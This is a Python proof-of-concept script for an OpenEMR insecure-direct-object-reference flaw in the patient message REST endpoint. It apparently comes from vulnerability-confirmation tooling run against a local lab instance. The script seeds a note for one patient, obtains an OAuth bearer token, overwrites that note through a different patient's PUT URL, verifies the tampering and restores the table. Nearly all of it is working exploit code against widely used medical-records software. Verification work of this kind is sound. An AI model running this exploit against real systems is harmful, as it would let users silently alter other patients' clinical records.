#!/usr/bin/env python3
"""
CVE-2026-25745 - OpenEMR <= 8.0.0 message/note REST update IDOR (destructive; snapshot/restore)

PUT /api/patient/:pid/message/:mid -> MessageService::update() runs
`UPDATE pnotes SET ... WHERE id = :mid` with NO pid binding (on 7.0.4.x the WHERE clause is
id only; the fix adds `pid = ? AND id = ?`). So an authenticated clinical user can edit ANY
patient's note by id through a DIFFERENT patient's URL (cross-patient write, CWE-639).

Confirm (seeded throwaway note, rolled back): snapshot pnotes -> seed a victim note owned by
patient VICTIM with a known body -> PUT it through patient ATTACKER_URL's message endpoint with
a new body -> read the note back: body changed while it still belongs to VICTIM proves the
missing ownership check -> restore pnotes.

Routed to 8081 (7.0.4.0, <= 8.0.0). Run under the playwright venv (OAuth bearer helper).
"""
import os, sys, json
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer
import db_snapshot as dbs

VICTIM = 1001
ATTACKER_URL = 1002
MID = 900055
ORIG = "AMNDR25745-VICTIM-ORIGINAL"
NEWB = "AMNDR25745-TAMPERED-VIA-OTHER-PATIENT"
SCOPE = "openid offline_access api:oemr user/patient.read user/patient.write"


def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8081")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    a, _ = ap.parse_known_args()
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    dbc = dbs.DB_CONTAINER[port]

    def q(sql):
        return dbs._sh(dbc, "mysql -uroot -proot openemr -N -e " + dbs._q(sql)).stdout.strip()

    dbs.snapshot(port, ["pnotes"])
    try:
        q(f"DELETE FROM pnotes WHERE id={MID}")
        dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
            f"INSERT INTO pnotes (id,date,body,pid,user,groupname,title,activity,authorized,"
            f"deleted,message_status,assigned_to) VALUES ({MID},NOW(),'{ORIG}',{VICTIM},'admin',"
            f"'Default','AMNDR',1,1,0,'New','admin')"))
        before = q(f"SELECT CONCAT(pid,'|',body) FROM pnotes WHERE id={MID}")

        r = get_bearer(a.target, a.user, a.password, scope=SCOPE)
        if not r["ok"]:
            print("[-] bearer failed:", r); return 3
        h = {"Authorization": "Bearer " + r["access_token"], "Content-Type": "application/json"}
        url = f"{a.target}/apis/default/api/patient/{ATTACKER_URL}/message/{MID}"
        body = {"body": NEWB, "groupname": "Default", "title": "AMNDR", "message_status": "New"}
        put = requests.put(url, headers=h, data=json.dumps(body), verify=False, timeout=30)
        after = q(f"SELECT CONCAT(pid,'|',body) FROM pnotes WHERE id={MID}")
        print(f"[proof] note id={MID} owner pid={VICTIM} before={before!r}")
        print(f"        PUT via URL pid={ATTACKER_URL} -> http {put.status_code} ; after={after!r}")
        owner, cur_body = (after.split("|", 1) + ["", ""])[:2]
        if cur_body == NEWB and owner == str(VICTIM):
            print("[+] CVE-2026-25745 CONFIRMED - patient 1001's note was edited through patient "
                  "1002's message endpoint (UPDATE pnotes WHERE id only, no pid check). Rolled back.")
            return 0
        print("[-] not confirmed"); return 2
    finally:
        dbs.restore(port, ["pnotes"])


if __name__ == "__main__":
    sys.exit(main())
